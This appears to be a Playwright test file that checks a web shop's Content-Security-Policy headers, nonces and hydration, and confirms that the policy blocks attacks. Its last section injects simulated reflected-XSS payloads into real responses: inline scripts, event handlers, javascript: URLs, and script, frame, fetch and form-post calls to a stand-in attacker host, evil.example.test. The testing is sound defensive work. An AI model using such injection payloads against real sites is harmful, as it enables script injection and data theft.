import { expect, test, type Page } from "@playwright/test";

/**
 * Content-Security-Policy in a REAL browser against the production build (Day 40). Policy construction and the proxy are
 * covered in tests/unit/csp.spec.ts; this proves the integration: nonces on every script, hydration, navigation and
 * interactions with no violation, and that the policy actually blocks what it claims to.
 */
const ROUTES = ["/", "/shop", "/products/wireless-anc-headphones", "/collections/audio", "/search?q=keyboard", "/cart", "/wishlist", "/gadget-match", "/login", "/register", "/forgot-password", "/privacy", "/admin/login", "/this-page-does-not-exist"];

type Violation = { directive: string; blocked: string; sample: string };

/** Records every CSP violation the browser reports, from the first script on the page. */
async function trackViolations(page: Page) {
  await page.addInitScript(() => {
    const w = window as unknown as { __csp: unknown[] };
    w.__csp = [];
    document.addEventListener("securitypolicyviolation", (e) => w.__csp.push({ directive: e.violatedDirective, blocked: e.blockedURI, sample: e.sample }));
  });
  const errors: string[] = [];
  page.on("pageerror", (e) => errors.push(e.message));
  page.on("console", (m) => {
    if (m.type() === "error" && /Content Security Policy|Refused to/i.test(m.text())) errors.push(m.text());
  });
  return {
    violations: () => page.evaluate(() => (window as unknown as { __csp: Violation[] }).__csp),
    errors: () => errors,
  };
}

const nonceOf = (csp: string | null) => csp?.match(/'nonce-([^']+)'/)?.[1];

test.describe("headers and nonces", () => {
  test("every page carries the policy, a unique nonce, and no weakening", async ({ request }) => {
    const nonces = new Set<string>();
    for (const path of ROUTES) {
      const res = await request.get(path);
      const csp = res.headers()["content-security-policy"];
      expect(csp, path).toBeTruthy();
      const nonce = nonceOf(csp)!;
      expect(nonce, path).toMatch(/^[A-Za-z0-9+/]{22}==$/);
      nonces.add(nonce);
      const script = csp.split("; ").find((d) => d.startsWith("script-src"))!;
      expect(script, path).not.toMatch(/unsafe-inline|unsafe-eval|\*/);
      expect(csp.split("; ").find((d) => d.startsWith("style-src "))!, path).not.toContain("unsafe-inline");
      expect(csp, path).toContain("frame-ancestors 'none'");
      expect(csp, path).toContain("object-src 'none'");
    }
    // Same path, repeatedly: still never the same nonce.
    for (let i = 0; i < 10; i++) nonces.add(nonceOf((await request.get("/shop")).headers()["content-security-policy"])!);
    expect(nonces.size).toBe(ROUTES.length + 10);
  });

  test("every script in the HTML (inline and external) carries THIS response's nonce, including the 404 page", async ({ request }) => {
    for (const path of ROUTES) {
      const res = await request.get(path);
      const nonce = nonceOf(res.headers()["content-security-policy"])!;
      const tags = (await res.text()).match(/<script\b[^>]*>/g) ?? [];
      expect(tags.length, path).toBeGreaterThan(0);
      for (const tag of tags) expect(tag, `${path}: ${tag.slice(0, 80)}`).toContain(`nonce="${nonce}"`);
    }
  });

  test("the nonce is never in a URL, cookie or redirect target (Next repeats it in the same response's preload Link header, which is expected)", async ({ request }) => {
    const res = await request.get("/shop");
    const nonce = nonceOf(res.headers()["content-security-policy"])!;
    for (const name of ["set-cookie", "location", "etag"]) expect(res.headers()[name] ?? "", name).not.toContain(nonce);
    const urls = [...(await res.text()).matchAll(/\b(?:href|src)="([^"]*)"/g)].map((m) => m[1]);
    expect(urls.length).toBeGreaterThan(5);
    for (const u of urls) expect(u).not.toContain(nonce);
    const redirect = await request.get("/account", { maxRedirects: 0 });
    expect(redirect.headers()["location"]).not.toContain(nonceOf(redirect.headers()["content-security-policy"])!);
  });

  test("the other security headers are intact", async ({ request }) => {
    const h = (await request.get("/shop")).headers();
    expect(h["x-content-type-options"]).toBe("nosniff");
    expect(h["x-frame-options"]).toBe("DENY");
    expect(h["referrer-policy"]).toBe("strict-origin-when-cross-origin");
    expect(h["cross-origin-opener-policy"]).toBe("same-origin");
    expect(h["cache-control"]).toMatch(/no-store|no-cache/); // a nonce page must never be shared-cached
    expect(h["x-powered-by"]).toBeUndefined();
  });

  test("private pages redirect with the policy attached and stay uncached", async ({ request }) => {
    const res = await request.get("/account", { maxRedirects: 0 });
    expect(res.status()).toBe(307);
    expect(res.headers()["content-security-policy"]).toBeTruthy();
    expect(res.headers()["cache-control"]).toContain("no-store");
  });
});

test.describe("browser: hydration and navigation", () => {
  test("no violation and no error on any route", async ({ page }) => {
    const t = await trackViolations(page);
    for (const path of ROUTES) {
      await page.goto(path);
      await page.waitForLoadState("networkidle");
      expect(await t.violations(), path).toEqual([]);
    }
    expect(t.errors()).toEqual([]);
  });

  test("hydration actually happens under the policy (client state works) and the 404 hydrates too", async ({ page }) => {
    const t = await trackViolations(page);
    await page.goto("/");
    const cart = page.getByRole("link", { name: /^Cart, \d+ items?$/ });
    await page.getByRole("button", { name: /^Add Open-back studio headphones to cart/ }).click();
    await expect(cart).toHaveAttribute("aria-label", "Cart, 1 item", { timeout: 5000 });
    await page.goto("/this-page-does-not-exist");
    const home = page.locator("main a[href^='/']").first();
    await expect(home).toBeVisible();
    const target = await home.getAttribute("href");
    await home.click(); // client-side navigation from the 404 page: it only works if the page hydrated
    await expect(page).toHaveURL(new RegExp(`${target}$`.replace(/\//g, "\\/")));
    expect(await t.violations()).toEqual([]);
    expect(t.errors()).toEqual([]);
  });

  test("client navigation, quick view, wishlist, search and the sign-in form raise no violation", async ({ page }) => {
    const t = await trackViolations(page);
    await page.goto("/shop");
    await page.getByRole("link", { name: /Open-back studio headphones/ }).first().click();
    await expect(page.getByRole("heading", { level: 1 })).toHaveText("Open-back studio headphones");
    await page.goBack();
    const quick = page.getByRole("button", { name: /^Quick view/ }).first();
    if (await quick.isVisible()) {
      await quick.click();
      await page.keyboard.press("Escape");
    }
    await page.getByRole("button", { name: /wishlist/i }).first().click();
    await page.goto("/search?q=keyboard");
    await page.goto("/login");
    await page.getByLabel(/email/i).first().fill("nobody@example.test");
    await page.getByLabel(/password/i).first().fill("definitely-wrong-1");
    await page.getByRole("button", { name: /sign in/i }).first().click();
    await page.waitForLoadState("networkidle");
    expect(await t.violations()).toEqual([]);
    expect(t.errors()).toEqual([]);
  });
});

/** Violation events are queued tasks: give them a moment. */
const settle = (page: Page) => page.waitForTimeout(400);

/** The browser's own refusal messages. (`document.write` replaces the document and its listeners, so the console is the record.) */
function refusals(page: Page) {
  const seen: string[] = [];
  page.on("console", (m) => {
    if (/Refused to|violates the following Content Security Policy/i.test(m.text())) seen.push(m.text()); // Chromium words it "Refused to …" or "Executing/Loading … violates …"
  });
  return seen;
}

/** Serves the REAL /privacy response (real headers, real nonce) with extra markup before </body>, as reflected XSS would. */
async function serveWithInjection(page: Page, html: string) {
  await page.route("**/privacy", async (route) => {
    const res = await route.fetch();
    const body = (await res.text()).replace("</body>", `${html}</body>`);
    await route.fulfill({ response: res, body });
  });
}

/**
 * Note on method: code run through Playwright's `evaluate` is trusted by the browser (like the console), and
 * `strict-dynamic` lets trusted code create scripts, and evaluate() temporarily allows eval. An attacker's markup is
 * PARSER-inserted, so injection is simulated by adding markup to the real server response (`serveWithInjection`), which is
 * what reflected XSS looks like to the browser. The eval check runs inside a script that really carries the page's nonce,
 * added after evaluate() has returned.
 */
test.describe("browser: the policy blocks what it claims to", () => {
  test("reflected inline script (no nonce, and a wrong nonce) does not run", async ({ page }) => {
    const seen = refusals(page);
    await serveWithInjection(page, `<script>window.__pwned = 1</script><script nonce="AAAAAAAAAAAAAAAAAAAAAA==">window.__pwned = 2</script>`);
    await page.goto("/privacy");
    await settle(page);
    expect(await page.evaluate(() => (window as unknown as { __pwned?: number }).__pwned)).toBeUndefined();
    expect(seen.filter((m) => /inline script/i.test(m))).toHaveLength(2);
    // The page itself still hydrates: only the injected markup was refused.
    await expect(page.getByRole("link", { name: /^Cart, \d+ items?$/ })).toBeVisible();
  });

  test("reflected inline event handlers and javascript: URLs do not run", async ({ page }) => {
    const seen = refusals(page);
    await serveWithInjection(page, `<img src="data:image/gif;base64,R0lGODlhAQABAAAAACw=" onload="window.__pwned2=true"><a id="x" href="javascript:window.__pwned3=true">x</a>`);
    await page.goto("/privacy");
    await page.locator("#x").evaluate((el) => (el as HTMLAnchorElement).click());
    await settle(page);
    expect(await page.evaluate(() => JSON.stringify([(window as unknown as Record<string, unknown>).__pwned2, (window as unknown as Record<string, unknown>).__pwned3]))).toBe("[null,null]");
    expect(seen.some((m) => /inline event handler/i.test(m))).toBe(true);
    expect(seen.some((m) => /JavaScript URL/i.test(m))).toBe(true);
  });

  test("reflected third-party script, frame, stylesheet, object and fetch are all refused", async ({ page }) => {
    const seen = refusals(page);
    await serveWithInjection(page, `<script src="https://evil.example.test/x.js"></script><iframe src="https://evil.example.test/"></iframe><link rel="stylesheet" href="https://evil.example.test/x.css"><object data="https://evil.example.test/x.swf"></object>`);
    await page.goto("/privacy");
    const fetched = await page.evaluate(() => fetch("https://evil.example.test/steal").then(() => "allowed", () => "blocked"));
    await settle(page);
    expect(fetched).toBe("blocked");
    for (const what of [/script 'https:\/\/evil/i, /fram(e|ing)/i, /stylesheet/i, /object|plugin/i, /connect/i]) {
      expect(seen.some((m) => what.test(m)), String(what)).toBe(true);
    }
  });

  test("an injected inline <style> element without the nonce is refused, but server-rendered style attributes keep working", async ({ page }) => {
    const t = await trackViolations(page);
    await page.goto("/privacy");
    const width = await page.evaluate(() => {
      const st = document.createElement("style");
      st.textContent = "body{outline:9px solid red}";
      document.head.append(st);
      return getComputedStyle(document.body).outlineWidth;
    });
    await settle(page);
    expect(width).not.toBe("9px");
    expect((await t.violations()).map((v) => v.directive)).toContain("style-src-elem");
    await page.goto("/shop");
    expect(await page.locator("[style*='background']").count()).toBeGreaterThan(0);
    const painted = await page.locator("[style*='background']").evaluateAll((els) => els.some((el) => getComputedStyle(el).backgroundColor !== "rgba(0, 0, 0, 0)" || getComputedStyle(el).backgroundImage !== "none"));
    expect(painted).toBe(true);
  });

  test("eval and new Function are refused even inside a script that carries the page's own nonce", async ({ page }) => {
    await page.goto("/privacy");
    // The script is added AFTER evaluate() returns: while evaluate runs, the DevTools protocol temporarily allows eval, which
    // would make this test pass or fail for the wrong reason.
    await page.evaluate(() => {
      const nonce = (document.querySelector("script[nonce]") as HTMLScriptElement).nonce;
      setTimeout(() => {
        const s = document.createElement("script");
        s.nonce = nonce;
        s.textContent = `window.__r = [0, 1].map((i) => { try { return i ? new Function("return 1")() : eval("1"); } catch (e) { return "blocked"; } })`;
        document.head.append(s);
      }, 0);
    });
    await settle(page);
    expect(await page.evaluate(() => (window as unknown as { __r: unknown[] }).__r)).toEqual(["blocked", "blocked"]);
  });

  test("a <base> tag and a cross-origin form post are refused", async ({ page }) => {
    const t = await trackViolations(page);
    await page.goto("/privacy");
    await page.evaluate(() => {
      const b = document.createElement("base");
      b.href = "https://evil.example.test/";
      document.head.prepend(b);
      const f = document.createElement("form");
      f.action = "https://evil.example.test/collect";
      f.method = "post";
      document.body.append(f);
      f.requestSubmit();
    });
    await settle(page);
    expect(new URL(page.url()).hostname).toBe("localhost");
    const directives = (await t.violations()).map((v) => v.directive);
    expect(directives).toContain("base-uri");
    expect(directives).toContain("form-action");
  });
});
